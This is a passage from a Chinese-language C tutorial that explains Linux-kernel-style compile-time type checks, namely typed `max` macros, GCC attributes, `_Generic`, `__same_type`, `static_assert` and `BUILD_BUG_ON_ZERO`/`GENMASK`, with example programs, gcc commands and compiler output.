- 變數名字用 `_a`，是為了不跟呼叫端的名字撞：如果呼叫 `max(_a, x)`，展開成 `typeof(_a) _a = (_a);`，右邊的 `_a` 指的是剛宣告、還沒初始化的那個，就錯了。kernel 用 `__UNIQUE_ID(x_)` 產生 `__UNIQUE_ID_x_123` 這種每次都不同的名字（`__COUNTER__` 每用一次加 1，再用 `##` 黏起來），徹底避開。

### 實驗：`(void)(&_a == &_b)` 是型別檢查

上面那一行看起來什麼都沒做。它的作用在兩個引數型別不同時才看得到。`mixmax.c`（檔案：[`mixmax.c`](../small-project/s1-12-preproc-safety/examples/gnu/mixmax.c)）完整原始碼：

```c
#include <stdio.h>

#define MAX(a, b)	((a) > (b) ? (a) : (b))

#define max(a, b) ({				\
	typeof(a) _a = (a);			\
	typeof(b) _b = (b);			\
	(void)(&_a == &_b);			\
	_a > _b ? _a : _b;			\
})

int main(void)
{
	int n = -1;
	unsigned int len = 10;

	printf("MAX = %d\n", MAX(n, len));
	printf("max = %d\n", max(n, len));
	return 0;
}
```

**不加任何 `-W` 選項編譯：只有 `max` 被抓到**

```sh
gcc mixmax.c -o mixmax && ./mixmax
```

```text
mixmax.c: In function ‘main’:
mixmax.c:8:20: warning: comparison of distinct pointer types lacks a cast
    8 |         (void)(&_a == &_b);                     \
      |                    ^~
mixmax.c:18:30: note: in expansion of macro ‘max’
   18 |         printf("max = %d\n", max(n, len));
      |                              ^~~
MAX = -1
max = -1
```

- 兩個都印 `-1`，答案錯了：最大值應該是 10。原因是[第 2 課〈有號和無號混在一起比較〉](./C的資料在記憶體裡長怎樣-位元組、指標、位元組順序與有號無號.md#七陷阱有號和無號混在一起比較)：`int` 和 `unsigned int` 比，`-1` 轉成 4294967295，比 10 大，所以選了 `n`；印的時候用 `%d`，又變回 `-1`。
- `&_a` 是 `int *`、`&_b` 是 `unsigned int *`。比較兩個**不同型別的指標**，gcc 一定警告（不用任何 `-W`）。所以這一行的唯一用途是：**兩個引數型別不同時，逼出一個警告**。`(void)` 把比較結果丟掉，最佳化後不產生任何指令。
- 加 `-Wall -Wextra` 時，`MAX` 那行也會有 `-Wsign-compare` 的警告（`-Wextra` 包含）；但 kernel 不開 `-Wsign-compare`（太多誤報），所以要靠巨集自己檢查。
- kernel 7.0 的 `max`（[`include/linux/minmax.h` 第 91～112 行](https://github.com/torvalds/linux/blob/v7.0/include/linux/minmax.h#L91-L112)）換了更精細的檢查：不要求型別完全一樣，只擋「有號和無號混用、而且有號那邊可能是負數」：

  ```c
  #define __careful_cmp_once(op, x, y, ux, uy) ({		\
  	auto ux = (x); auto uy = (y);			\
  	BUILD_BUG_ON_MSG(!__types_ok(ux, uy),		\
  		#op"("#x", "#y") signedness error");	\
  	__cmp(op, ux, uy); })

  #define __careful_cmp(op, x, y) \
  	__careful_cmp_once(op, x, y, __UNIQUE_ID(x_), __UNIQUE_ID(y_))

  #define max(x, y)	__careful_cmp(max, x, y)
  ```

  這一段用到本課教的每一樣東西：`({ })` 與 `auto`（只算一次）、`__UNIQUE_ID`（不撞名）、`#op"("#x", "#y")`（把呼叫的原文變成錯誤訊息，例如 `max(n, len) signedness error`），`__cmp` 裡還有 `__cmp_op_##op`（`max` 黏成 `__cmp_op_max`，定義成 `>`）。`BUILD_BUG_ON_MSG` 讓條件不成立時**編譯失敗**，不是警告。

### `__attribute__`：讓編譯器多幫你檢查

文法：`__attribute__((屬性, 屬性(參數), …))`，寫在宣告的前面（函式），或型別與名字之間（變數）。兩層括號是故意的：這樣可以用巨集把整個 `__attribute__(...)` 換成空的，給不支援的編譯器用。[第 10 課](./struct與函式指標-記憶體版面與對齊、union、enum、const與操作表.md)用過 `packed`。

`attr.c`（檔案：[`attr.c`](../small-project/s1-12-preproc-safety/examples/gnu/attr.c)）完整原始碼，四個屬性：

```c
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>

__attribute__((format(printf, 1, 2)))
static void log_msg(const char *fmt, ...)
{
	va_list ap;

	va_start(ap, fmt);
	vprintf(fmt, ap);
	va_end(ap);
}

__attribute__((noreturn))
static void die(const char *why)
{
	fprintf(stderr, "fatal: %s\n", why);
	exit(1);
}

__attribute__((warn_unused_result))
static int reserve(int n)
{
	return n > 100 ? -1 : 0;
}

static int pick(int x)
{
	if (x > 0)
		return x;
	die("x must be positive");
}

int main(void)
{
	int __attribute__((unused)) debug_level = 3;
	long big = 5;

	log_msg("big = %d\n", big);
	reserve(200);
	return pick(1) - 1;
}
```

`noattr.c`（檔案：[`noattr.c`](../small-project/s1-12-preproc-safety/examples/gnu/noattr.c)）是同一支程式把四個 `__attribute__` 全部拿掉（`int debug_level = 3;`），其他一個字都沒改。

**有屬性：抓到兩個真的 bug**

```sh
gcc -Wall -Wextra attr.c -o attr && ./attr; echo "exit=$?"
```

```text
attr.c: In function ‘main’:
attr.c:40:25: warning: format ‘%d’ expects argument of type ‘int’, but argument 2 has type ‘long int’ [-Wformat=]
   40 |         log_msg("big = %d\n", big);
      |                        ~^     ~~~
      |                         |     |
      |                         int   long int
      |                        %ld
attr.c:41:9: warning: ignoring return value of ‘reserve’ declared with attribute ‘warn_unused_result’ [-Wunused-result]
   41 |         reserve(200);
      |         ^~~~~~~~~~~~
big = 5
exit=0
```

**沒有屬性：真的 bug 沒抓到，倒是報了兩個假的**

```sh
gcc -Wall -Wextra noattr.c -o noattr && ./noattr; echo "exit=$?"
```

```text
noattr.c: In function ‘main’:
noattr.c:34:13: warning: unused variable ‘debug_level’ [-Wunused-variable]
   34 |         int debug_level = 3;
      |             ^~~~~~~~~~~
noattr.c: In function ‘pick’:
noattr.c:30:1: warning: control reaches end of non-void function [-Wreturn-type]
   30 | }
      | ^
big = 5
exit=0
```

逐個屬性對照兩次的輸出：

| 屬性 | 告訴編譯器什麼 | 有它 | 沒它 |
|---|---|---|---|
| `format(printf, 1, 2)` | 第 1 個參數是 `printf` 格式字串，可變參數從第 2 個開始 | 照 `printf` 的規則檢查：`%d` 配 `long` 是錯的 | `log_msg` 只是普通函式，不檢查 |
| `warn_unused_result` | 回傳值一定要用 | 丟掉 `reserve` 的回傳值（它說失敗了）就警告 | 不警告，失敗被安靜地忽略 |
| `noreturn` | 這個函式不會回來 | `pick` 呼叫 `die` 之後不會走到函式結尾，不警告 | 編譯器以為 `die` 會回來，`pick` 結尾沒有 `return`，警告 |
| `unused` | 這個變數可能沒用到，是故意的 | 不警告 | `-Wunused-variable` 警告 |

kernel 把這些包成短名字（[`include/linux/compiler_attributes.h`](https://github.com/torvalds/linux/blob/v7.0/include/linux/compiler_attributes.h)）：`__printf(a, b)`、`__noreturn`、`__must_check`、`__maybe_unused`、`__packed`、`__aligned(x)`、`__section(s)`、`__weak`……。例如 `printk` 的宣告是 `__printf(1, 2) int _printk(const char *fmt, ...);`，所以 kernel 裡每一個 `printk` 的格式都會被檢查。

### 編譯期的型別檢查：`_Generic`、`__same_type`、`static_assert`

上面的 `(void)(&_a == &_b)` 是最簡單的一種型別檢查：型別不同時**警告**。kernel 還有另外幾樣工具，前幾課讀 kernel 原始碼時都碰到了、但說「第 12 課再講」：

| 前幾課在哪裡碰到 | 用到的工具 |
|---|---|
| [第 9 課課後討論第 10 章](./位元運算與型別轉換-遮罩、位移的陷阱、整數提升與浮點數.md#10-整數提升的範圍只有比-int-小的才提升結果的型別怎麼決定)的 `TYPE(x)` | `_Generic` |
| [第 10 課〈`volatile`〉](./struct與函式指標-記憶體版面與對齊、union、enum、const與操作表.md#volatile每一次讀寫都要真的去碰記憶體)的 `READ_ONCE` | `__unqual_scalar_typeof`（用 `_Generic` 做的） |
| [第 11 課〈`container_of`〉](./動態記憶體與鏈結串列-malloc與free、記憶體錯誤與ASan、指標的指標、list_head與container_of、goto清理.md#container_of從成員退回整個-struct)的 kernel 定義 | `static_assert`、`__same_type` |
| [第 9 課〈kernel 的 `BIT()` 與 `GENMASK()`〉](./位元運算與型別轉換-遮罩、位移的陷阱、整數提升與浮點數.md#kernel-的-bit-與-genmask) | `BUILD_BUG_ON_ZERO`（`static_assert` 的變形） |

這一小節回答的問題是：**巨集只是貼文字，它怎麼知道引數是什麼型別？型別不對時，怎麼讓編譯直接失敗？** 這些工具有一個共同點：都在**編譯時**決定，不產生任何執行時的程式碼。

#### `_Generic`：依型別選一個運算式

文法（C11 標準）：

```text
_Generic( 控制運算式 , 型別1: 運算式1 , 型別2: 運算式2 , … , default: 運算式N )
```

- 編譯器看「控制運算式」的**型別**，跟後面的 `型別:` 一個一個比，選中哪一個，整個 `_Generic(...)` 就換成那個運算式；都沒有就選 `default`（沒寫 `default` 又沒選中，就編譯錯誤）。
- 控制運算式**不會被執行**，只看型別（跟 `sizeof`、`typeof` 一樣）。
- 比的是型別本身，不會幫你轉型：`char`、`signed char`、`unsigned char` 是三個不同的型別，`long` 和 `long long` 也不同（即使都是 8 byte）。

`generic.c`（檔案：[`generic.c`](../small-project/s1-12-preproc-safety/examples/gnu/generic.c)）完整原始碼：

```c
#include <stdio.h>

#define TYPE_NAME(x) _Generic((x),		\
	char:		"char",			\
	short:		"short",		\
	int:		"int",			\
	unsigned int:	"unsigned int",		\
	long:		"long",			\
	double:		"double",		\
	default:	"其他")

int main(void)
{
	char c = 'A';
	short s = 2;
	const int ci = 7;
	int k = 0;

	printf("c       -> %s\n", TYPE_NAME(c));
	printf("c + 1   -> %s\n", TYPE_NAME(c + 1));
	printf("'A'     -> %s\n", TYPE_NAME('A'));
	printf("s       -> %s\n", TYPE_NAME(s));
	printf("ci      -> %s\n", TYPE_NAME(ci));
	printf("1u      -> %s\n", TYPE_NAME(1u));
	printf("2.0f    -> %s\n", TYPE_NAME(2.0f));
	printf("k++     -> %s, k = %d\n", TYPE_NAME(k++), k);
	return 0;
}
```

```sh
gcc -Wall -Wextra generic.c -o generic && ./generic
```

```text
c       -> char
c + 1   -> int
'A'     -> int
s       -> short
ci      -> int
1u      -> unsigned int
2.0f    -> 其他
k++     -> int, k = 0
```

- `c + 1` 是 `int`：整數提升（[第 9 課第六節](./位元運算與型別轉換-遮罩、位移的陷阱、整數提升與浮點數.md#六整數提升比-int-小的先變成-int)）。`'A'` 是 `int`：字元常數的型別本來就是 `int`（[第 2 課延伸〈字元常數〉](./字元是什麼-char就是1byte的整數與ASCII和UTF-8.md#三c-的字元常數單引號而且型別是-int)）。
- `ci` 宣告成 `const int`，選到的卻是 `int`：控制運算式先做「左值轉換」（lvalue conversion，把變數當成「它的值」來看），值沒有 `const` 可言，所以 `const`、`volatile` 被**去掉**。下一段 `READ_ONCE` 就靠這一點。
- `2.0f` 是 `float`，表裡沒有 `float`，選 `default`。
- `k++` 選到 `int`，但印出的 `k` 還是 0：控制運算式沒有被執行。

#### 用 `_Generic` 去掉 `const`／`volatile`：`READ_ONCE` 的 `__unqual_scalar_typeof`

[第 10 課〈`volatile`〉](./struct與函式指標-記憶體版面與對齊、union、enum、const與操作表.md#volatile每一次讀寫都要真的去碰記憶體)看過 `READ_ONCE` 的核心（[`include/asm-generic/rwonce.h` 第 44 行](https://github.com/torvalds/linux/blob/v7.0/include/asm-generic/rwonce.h#L44)）：

```c
#define __READ_ONCE(x)	(*(const volatile __unqual_scalar_typeof(x) *)&(x))
```

它要的是「`x` 的型別，但拿掉 `const`、`volatile`」。為什麼不直接寫 `typeof(x)`？因為 `typeof` 會**保留** `const`、`volatile`。`READ_ONCE` 讀出來的值常常存進一個區域變數（`typeof(x) v = READ_ONCE(x);` 這種寫法），如果 `x` 本身是 `volatile`，區域變數也變成 `volatile`，編譯器對它的每次讀寫都得真的碰記憶體，白白變慢；如果 `x` 是 `const`，區域變數連改都不能改。

kernel 的 `__unqual_scalar_typeof`（[`include/linux/compiler_types.h` 第 628～640 行](https://github.com/torvalds/linux/blob/v7.0/include/linux/compiler_types.h#L628-L640)，GPL-2.0）：

```c
#define __scalar_type_to_expr_cases(type)				\
		unsigned type:	(unsigned type)0,			\
		signed type:	(signed type)0

#define __unqual_scalar_typeof(x) typeof(				\
		_Generic((x),						\
			 char:	(char)0,				\
			 __scalar_type_to_expr_cases(char),		\
			 __scalar_type_to_expr_cases(short),		\
			 __scalar_type_to_expr_cases(int),		\
			 __scalar_type_to_expr_cases(long),		\
			 __scalar_type_to_expr_cases(long long),	\
			 default: (x)))
```

由內往外讀：

1. `__scalar_type_to_expr_cases(int)` 展開成兩個分支：`unsigned int: (unsigned int)0, signed int: (signed int)0`。
2. `_Generic((x), …)`：上一段說過，控制運算式的 `const`／`volatile` 會被去掉。所以 `x` 是 `const volatile int` 時，比對的是 `int`，選中 `(signed int)0`，一個**沒有** `const`／`volatile` 的 `int` 運算式。
3. 外面再包 `typeof(...)`：取這個運算式的型別，得到乾淨的 `int`。
4. 不是整數的（指標、`struct`）選 `default: (x)`，型別照舊。

`unqual.c`（檔案：[`unqual.c`](../small-project/s1-12-preproc-safety/examples/gnu/unqual.c)）完整原始碼。兩個函式只差在區域變數 `v` 的型別寫法：

```c
#include <stdio.h>

/* 從 Linux 7.0 include/linux/compiler_types.h 摘出（GPL-2.0） */
#define __scalar_type_to_expr_cases(type)				\
		unsigned type:	(unsigned type)0,			\
		signed type:	(signed type)0

#define __unqual_scalar_typeof(x) typeof(				\
		_Generic((x),						\
			 char:	(char)0,				\
			 __scalar_type_to_expr_cases(char),		\
			 __scalar_type_to_expr_cases(short),		\
			 __scalar_type_to_expr_cases(int),		\
			 __scalar_type_to_expr_cases(long),		\
			 __scalar_type_to_expr_cases(long long),	\
			 default: (x)))

int twice_keep(const volatile int *p)
{
	typeof(*p) v = *p;		/* v 是 const volatile int */

	return v + v;
}

int twice_unqual(const volatile int *p)
{
	__unqual_scalar_typeof(*p) v = *p;	/* v 是 int */

	return v + v;
}

int main(void)
{
	const volatile int flag = 5;
	__unqual_scalar_typeof(flag) copy = flag;

	copy++;
#ifdef BAD
	typeof(flag) bad = flag;

	bad++;
#endif
	printf("%d %d %d\n", copy, twice_keep(&flag), twice_unqual(&flag));
	return 0;
}
```

**執行**

```sh
gcc -Wall -Wextra unqual.c -o unqual && ./unqual
```

```text
6 10 10
```

- `copy` 的型別是 `int`，可以 `copy++`。

**改用 `typeof`：區域變數變成唯讀**

```sh
gcc -Wall -Wextra -DBAD unqual.c -o unqual 2>&1 | grep error   # -DBAD 打開 typeof(flag) bad 那段
```

```text
unqual.c:41:12: error: increment of read-only variable ‘bad’
```

- `typeof(flag)` 是 `const volatile int`，連 `const` 一起帶過來了。

**`volatile` 帶過來的代價：看組合語言**

```sh
gcc -O2 -S -o - unqual.c | awk '/^twice_keep:/,/ret/' | grep -v cfi_
```

```text
twice_keep:
.LFB23:
	endbr64
	movl	(%rdi), %eax
	movl	%eax, -4(%rsp)
	movl	-4(%rsp), %eax
	movl	-4(%rsp), %edx
	addl	%edx, %eax
	ret
```

```sh
gcc -O2 -S -o - unqual.c | awk '/^twice_unqual:/,/ret/' | grep -v cfi_
```

```text
twice_unqual:
.LFB24:
	endbr64
	movl	(%rdi), %eax
	addl	%eax, %eax
	ret
```

（`grep -v cfi_` 刪掉了 `.cfi_startproc` 這種給除錯器用的指示。）

- 兩個函式都只從 `*p` 讀**一次**（`movl (%rdi), %eax`），這是 `*p` 本身是 `volatile` 要求的。
- `twice_keep` 的 `v` 也是 `volatile`：`-O2` 照樣把它放進堆疊（`movl %eax, -4(%rsp)`），`v + v` 又真的從堆疊讀兩次（`-4(%rsp)` 讀進 `%eax`、`%edx`），才相加。
- `twice_unqual` 的 `v` 是普通的 `int`：值留在暫存器，`addl %eax, %eax` 一行算完。

#### `__same_type`：兩個型別一不一樣

kernel 的定義（[`include/linux/compiler_types.h` 第 617 行](https://github.com/torvalds/linux/blob/v7.0/include/linux/compiler_types.h#L617)，GPL-2.0）：

```c
#define __same_type(a, b) __builtin_types_compatible_p(typeof(a), typeof(b))
```

`__builtin_types_compatible_p(型別1, 型別2)` 是 gcc 的內建函式：兩個型別相容是 1、不相容是 0，**在編譯時就算出來**，是一個常數。它忽略最外層的 `const`／`volatile`。

`sametype.c`（檔案：[`sametype.c`](../small-project/s1-12-preproc-safety/examples/gnu/sametype.c)）完整原始碼：

```c
#include <stdio.h>

#define __same_type(a, b) __builtin_types_compatible_p(typeof(a), typeof(b))

int main(void)
{
	int i = 0;
	const int ci = 0;
	unsigned int u = 0;
	long l = 0;
	long long ll = 0;
	char buf[8];
	char *p = buf;

	printf("int       vs const int : %d\n", __same_type(i, ci));
	printf("int       vs unsigned  : %d\n", __same_type(i, u));
	printf("long      vs long long : %d\n", __same_type(l, ll));
	printf("char[8]   vs char *    : %d\n", __same_type(buf, p));
	printf("char[8]   vs &buf[0]   : %d\n", __same_type(buf, &buf[0]));
	printf("char *    vs &buf[0]   : %d\n", __same_type(p, &buf[0]));
	printf("sizeof(long) = %zu, sizeof(long long) = %zu\n", sizeof(l), sizeof(ll));
	return 0;
}
```

```sh
gcc -Wall -Wextra sametype.c -o sametype && ./sametype
```

```text
int       vs const int : 1
int       vs unsigned  : 0
long      vs long long : 0
char[8]   vs char *    : 0
char[8]   vs &buf[0]   : 0
char *    vs &buf[0]   : 1
sizeof(long) = 8, sizeof(long long) = 8
```

- `int` 和 `const int`：1，最外層的 `const` 不算。
- `long` 和 `long long`：0，大小一樣（8 byte）也是兩個不同的型別。
- `char[8]` 和 `char *`：0。`typeof(buf)` 是陣列型別 `char[8]`，不會退化成指標（[第 3 課第三節](./陣列、字串與指標運算-C不檢查邊界與用gdb找segfault.md#三陣列名稱什麼時候變成指標什麼時候不會)）。kernel 的 `ARRAY_SIZE` 就靠這一點檢查「傳進來的是不是陣列」：`__same_type((a), &(a)[0])` 是 1 就代表 `a` 其實是指標，編譯失敗（[`include/linux/compiler.h` 第 207～208 行](https://github.com/torvalds/linux/blob/v7.0/include/linux/compiler.h#L207-L208)）。
- `__same_type` 只是算出 0 或 1，**自己不會讓編譯失敗**。要失敗，得配下一個工具。

#### `static_assert`：條件不成立就編譯失敗

C11 的 `_Static_assert(常數運算式, "訊息");`：編譯時算那個運算式，是 0 就**編譯失敗**並印出訊息；不是 0 就什麼都不產生。它可以寫在函式外面，也可以寫在函式裡面（當成一個宣告）。

kernel 包了一層，讓訊息可以不寫（[`include/linux/build_bug.h` 第 79～80 行](https://github.com/torvalds/linux/blob/v7.0/include/linux/build_bug.h#L79-L80)，GPL-2.0）：

```c
#define static_assert(expr, ...) __static_assert(expr, ##__VA_ARGS__, #expr)
#define __static_assert(expr, msg, ...) _Static_assert(expr, msg)
```

這是第三節〈可變參數巨集〉的 `##__VA_ARGS__` 加上 `#`：

| 呼叫 | 第一層展開 | `__static_assert` 的 `msg` 拿到 | 結果 |
|---|---|---|---|
| `static_assert(X)` | `__static_assert(X, "X")`（`...` 是空的，`##` 吃掉逗號） | `"X"` | `_Static_assert(X, "X")` |
| `static_assert(X, "訊息")` | `__static_assert(X, "訊息", "X")` | `"訊息"`（`"X"` 掉進 `__static_assert` 自己的 `...`，沒用到） | `_Static_assert(X, "訊息")` |

`assert.c`（檔案：[`assert.c`](../small-project/s1-12-preproc-safety/examples/gnu/assert.c)）完整原始碼。`container_of` 照抄 kernel（[`include/linux/container_of.h` 第 19～23 行](https://github.com/torvalds/linux/blob/v7.0/include/linux/container_of.h#L19-L23)），`struct task` 跟[第 11 課〈`container_of`〉](./動態記憶體與鏈結串列-malloc與free、記憶體錯誤與ASan、指標的指標、list_head與container_of、goto清理.md#container_of從成員退回整個-struct)的一樣：

```c
#include <stddef.h>
#include <stdio.h>

/* 從 Linux 7.0 摘出（GPL-2.0）：include/linux/build_bug.h、compiler_types.h、container_of.h */
#define static_assert(expr, ...) __static_assert(expr, ##__VA_ARGS__, #expr)
#define __static_assert(expr, msg, ...) _Static_assert(expr, msg)
#define __same_type(a, b) __builtin_types_compatible_p(typeof(a), typeof(b))

#define container_of(ptr, type, member) ({				\
	void *__mptr = (void *)(ptr);					\
	static_assert(__same_type(*(ptr), ((type *)0)->member) ||	\
		      __same_type(*(ptr), void),			\
		      "pointer type mismatch in container_of()");	\
	((type *)(__mptr - offsetof(type, member))); })

struct list_head {
	struct list_head *next, *prev;
};

struct task {
	int pid;
	char name[12];
	struct list_head all;
};

struct hdr {
	char tag;
	int len;
};

static_assert(sizeof(struct list_head) == 16);
#ifdef BAD_SIZE
static_assert(sizeof(struct hdr) == 5);
#endif

int main(void)
{
	struct task t = { .pid = 42, .name = "init" };
	struct list_head *p = &t.all;
	struct task *back = container_of(p, struct task, all);

#ifdef BAD_MEMBER
	back = container_of(p, struct task, pid);
#endif
	printf("pid = %d, name = %s\n", back->pid, back->name);
	return 0;
}
```

**正常：兩個 `static_assert` 都成立，什麼都不產生**

```sh
gcc -Wall -Wextra assert.c -o assert && ./assert
```

```text
pid = 42, name = init
```

**`struct hdr` 有補齊，不是 5 byte：編譯失敗**

```sh
gcc -Wall -Wextra -DBAD_SIZE assert.c -o assert 2>&1 | grep -E "error|note"
```

```text
assert.c:6:41: error: static assertion failed: "sizeof(struct hdr) == 5"
assert.c:5:34: note: in expansion of macro ‘__static_assert’
assert.c:33:1: note: in expansion of macro ‘static_assert’
```

```sh
gcc -E -P -DBAD_SIZE assert.c | grep "_Static_assert" | head -2
```

```text
_Static_assert(sizeof(struct list_head) == 16, "sizeof(struct list_head) == 16");
_Static_assert(sizeof(struct hdr) == 5, "sizeof(struct hdr) == 5");
```

- `char tag` 後面補 3 byte 讓 `int len` 對齊到 4 的倍數（[第 10 課〈對齊規則〉](./struct與函式指標-記憶體版面與對齊、union、enum、const與操作表.md#對齊規則每個欄位放在自己大小的倍數上)），`sizeof` 是 8，條件是 0。
- 沒寫訊息，錯誤訊息就是條件的原文：`#expr` 把它變成了字串。kernel 用這種寫法釘住「這個 `struct` 一定是幾 byte」，例如要跟硬體或檔案格式對齊的結構，有人加欄位改壞了，編譯當場失敗。

#### 回頭看 `container_of` 的型別檢查

[第 11 課〈`container_of`〉](./動態記憶體與鏈結串列-malloc與free、記憶體錯誤與ASan、指標的指標、list_head與container_of、goto清理.md#container_of從成員退回整個-struct)說 kernel 的版本「多檢查型別、算法不變」。現在可以讀懂那一行了：

```sh
gcc -Wall -Wextra -DBAD_MEMBER assert.c -o assert 2>&1 | grep -E "error|note"   # 把 all 寫錯成 pid
```

```text
assert.c:6:41: error: static assertion failed: "pointer type mismatch in container_of()"
assert.c:5:34: note: in expansion of macro ‘__static_assert’
assert.c:11:9: note: in expansion of macro ‘static_assert’
assert.c:43:16: note: in expansion of macro ‘container_of’
```

```sh
gcc -E -P -DBAD_MEMBER assert.c | grep -o "_Static_assert([^;]*;" | sed -n 3p
```

```text
_Static_assert(__builtin_types_compatible_p(typeof(*(p)), typeof(((struct task *)0)->pid)) || __builtin_types_compatible_p(typeof(*(p)), typeof(void)), "pointer type mismatch in container_of()");
```

- `typeof(*(p))`：`p` 是 `struct list_head *`，`*p` 是 `struct list_head`。
- `typeof(((struct task *)0)->pid)`：`pid` 欄位的型別 `int`（[第 11 課那一節的「補充」](./動態記憶體與鏈結串列-malloc與free、記憶體錯誤與ASan、指標的指標、list_head與container_of、goto清理.md#container_of從成員退回整個-struct)講過 `((type *)0)->member` 只取型別、不讀位址 0）。
- `struct list_head` 和 `int` 不相容，`__builtin_types_compatible_p` 是 0；後面的 `|| … void` 是允許傳 `void *` 進來（不檢查）。整個條件是 0，`_Static_assert` 讓編譯失敗。沒有這一行，`container_of(p, struct task, pid)` 會安靜地減錯偏移（減 0 而不是減 16），執行時才出事。

#### 在運算式裡讓編譯失敗：`BUILD_BUG_ON_ZERO` 與 `GENMASK`

`_Static_assert` 是一個**宣告**，不能放在運算式裡（例如 `x = _Static_assert(…) + 1;` 不合法）。可是 `GENMASK(h, l)` 是一個運算式，它想在 `l > h`（參數順序寫反）時編譯失敗。kernel 的做法（[`include/linux/compiler.h` 第 203 行](https://github.com/torvalds/linux/blob/v7.0/include/linux/compiler.h#L203)，GPL-2.0）：

```c
#define __BUILD_BUG_ON_ZERO_MSG(e, msg, ...) ((int)sizeof(struct {_Static_assert(!(e), msg);}))
```

由內往外：

1. `struct { _Static_assert(!(e), msg); }`：一個沒有名字的 `struct`，裡面只有一個 `_Static_assert`（`struct` 裡也可以放）。`e` 成立時，`!(e)` 是 0，編譯失敗。
2. `sizeof(struct { … })`：這個 `struct` 沒有任何欄位，GNU C 裡大小是 0。`sizeof` 是運算式，所以整個東西可以放進運算式裡。
3. `(int)`：轉成 `int`。條件不成立時，整個運算式就是**值為 0 的 `int`**，加到別的值上不改變結果。

kernel 的 `GENMASK`（[`include/linux/bits.h` 第 34、46～51 行](https://github.com/torvalds/linux/blob/v7.0/include/linux/bits.h#L34-L51)，GPL-2.0）：

```c
#define GENMASK_INPUT_CHECK(h, l) BUILD_BUG_ON_ZERO(const_true((l) > (h)))

#define GENMASK_TYPE(t, h, l)					\
	((t)(GENMASK_INPUT_CHECK(h, l) +			\
	     (type_max(t) << (l) &				\
	      type_max(t) >> (BITS_PER_TYPE(t) - 1 - (h)))))

#define GENMASK(h, l)		GENMASK_TYPE(unsigned long, h, l)
```

- `GENMASK_INPUT_CHECK(h, l)`：`l > h` 時編譯失敗，否則是 0。`const_true(x)` 是「`x` 是編譯時常數而且為真」，讓傳變數進來時不會誤判。
- 後面才是真正的遮罩：`type_max(unsigned long)` 是 64 個 1。`<< (l)` 把低 `l` 位清成 0；`>> (63 - h)` 把高於第 `h` 位的清成 0；兩者 `&` 起來，就是第 `h`～`l` 位全是 1。

`genmask.c`（檔案：[`genmask.c`](../small-project/s1-12-preproc-safety/examples/gnu/genmask.c)）完整原始碼。這是**照 kernel 簡化的版本**：型別固定成 `unsigned long`，`type_max` 換成 `~0UL`，`BITS_PER_TYPE` 換成 64，`const_true` 拿掉（只傳常數）：

```c
#include <stdio.h>

/* 照 Linux 7.0 的 BUILD_BUG_ON_ZERO 與 GENMASK 簡化（型別固定成 unsigned long，64 位元） */
#define BUILD_BUG_ON_ZERO(e) \
	((int)sizeof(struct { _Static_assert(!(e), #e " is true"); }))

#define GENMASK(h, l)							\
	((unsigned long)(BUILD_BUG_ON_ZERO((l) > (h)) +			\
			 (~0UL << (l) & ~0UL >> (64 - 1 - (h)))))

int main(void)
{
	printf("BUILD_BUG_ON_ZERO(1 > 2) = %d\n", BUILD_BUG_ON_ZERO(1 > 2));
	printf("GENMASK(7, 4)   = %#lx\n", GENMASK(7, 4));
	printf("GENMASK(39, 21) = %#lx\n", GENMASK(39, 21));
	printf("GENMASK(0, 0)   = %#lx\n", GENMASK(0, 0));
	printf("GENMASK(63, 0)  = %#lx\n", GENMASK(63, 0));
#ifdef BAD
	printf("GENMASK(4, 7)   = %#lx\n", GENMASK(4, 7));
#endif
	return 0;
}
```

```sh
gcc -Wall -Wextra genmask.c -o genmask && ./genmask
```

```text
BUILD_BUG_ON_ZERO(1 > 2) = 0
GENMASK(7, 4)   = 0xf0
GENMASK(39, 21) = 0xffffe00000
GENMASK(0, 0)   = 0x1
GENMASK(63, 0)  = 0xffffffffffffffff
```

- `GENMASK(39, 21)` 就是[第 9 課〈kernel 的 `BIT()` 與 `GENMASK()`〉](./位元運算與型別轉換-遮罩、位移的陷阱、整數提升與浮點數.md#kernel-的-bit-與-genmask)引的註解例子 `0x000000ffffe00000`。
- `GENMASK(7, 4)`：`~0UL << 4` 是低 4 位為 0，`~0UL >> 56` 是只剩低 8 位為 1，`&` 起來是第 4～7 位，`0xf0`。

**參數順序寫反：編譯失敗**

```sh
gcc -Wall -Wextra -DBAD genmask.c -o genmask 2>&1 | grep error   # -DBAD 打開 GENMASK(4, 7)
```

```text
genmask.c:5:31: error: static assertion failed: "(7) > (4) is true"
```

```sh
gcc -E -P genmask.c | grep "7, 4"
```

```text
 printf("GENMASK(7, 4)   = %#lx\n", ((unsigned long)(((int)sizeof(struct { _Static_assert(!((4) > (7)), "(4) > (7)" " is true"); })) + (~0UL << (4) & ~0UL >> (64 - 1 - (7))))));
```

- 上面是 `GENMASK(7, 4)`（正確順序）展開的樣子：`_Static_assert` 被包在 `sizeof(struct { … })` 裡，混在一個加法運算式中。
- 沒有空的 `struct` 這個 GNU 擴充就做不到：`gcc -std=gnu17 -pedantic` 會警告 `struct has no members`。

#### 五種檢查的比較

| 工具 | 是什麼 | 結果 | 失敗時 |
|---|---|---|---|
| `(void)(&_a == &_b)` | 比較兩個指標 | 不產生程式碼 | **警告** `comparison of distinct pointer types` |
| `_Generic` | C11：依型別選一個運算式 | 選中的那個運算式 | 沒選中又沒 `default`：編譯錯誤 |
| `__same_type` | gcc 內建：兩個型別相不相容 | 編譯時常數 0 或 1 | 自己不會失敗，要配 `static_assert` |
| `static_assert` | C11：常數條件為 0 就失敗 | 宣告，不產生程式碼 | **編譯錯誤**，印訊息 |
| `BUILD_BUG_ON_ZERO` | `static_assert` 包進 `sizeof(struct {})` | 運算式，值是 0 | **編譯錯誤** |

---

## 五、條件編譯：`#ifdef` 與 kernel 的 `IS_ENABLED`

### 文法：七個指示詞

| 指示詞 | 意思 |
|---|---|
| `#if 常數運算式` | 運算式不是 0 才保留下面那段。運算式只能用整數常數和巨集（前處理時還沒有變數）；沒定義的名字當成 0 |
| `#ifdef 名字` | 名字有被 `#define`（值是什麼都可以，包括空的）才保留 |
| `#ifndef 名字` | 名字沒被 `#define` 才保留（include guard 用這個） |
| `#elif 運算式` | 前面的都沒成立、這個成立才保留；`#elifdef`、`#elifndef` 是 C23 新增的 |
| `#else` | 前面都沒成立才保留 |
| `#endif` | 結束 |
| `defined(名字)` | 寫在 `#if` 裡的運算子，名字有定義是 1，否則 0：`#if defined(A) && !defined(B)` |

沒被保留的那一段，前處理器**直接刪掉**，編譯器根本看不到。`#if 0 … #endif` 因此常被用來「關掉一大段程式」。

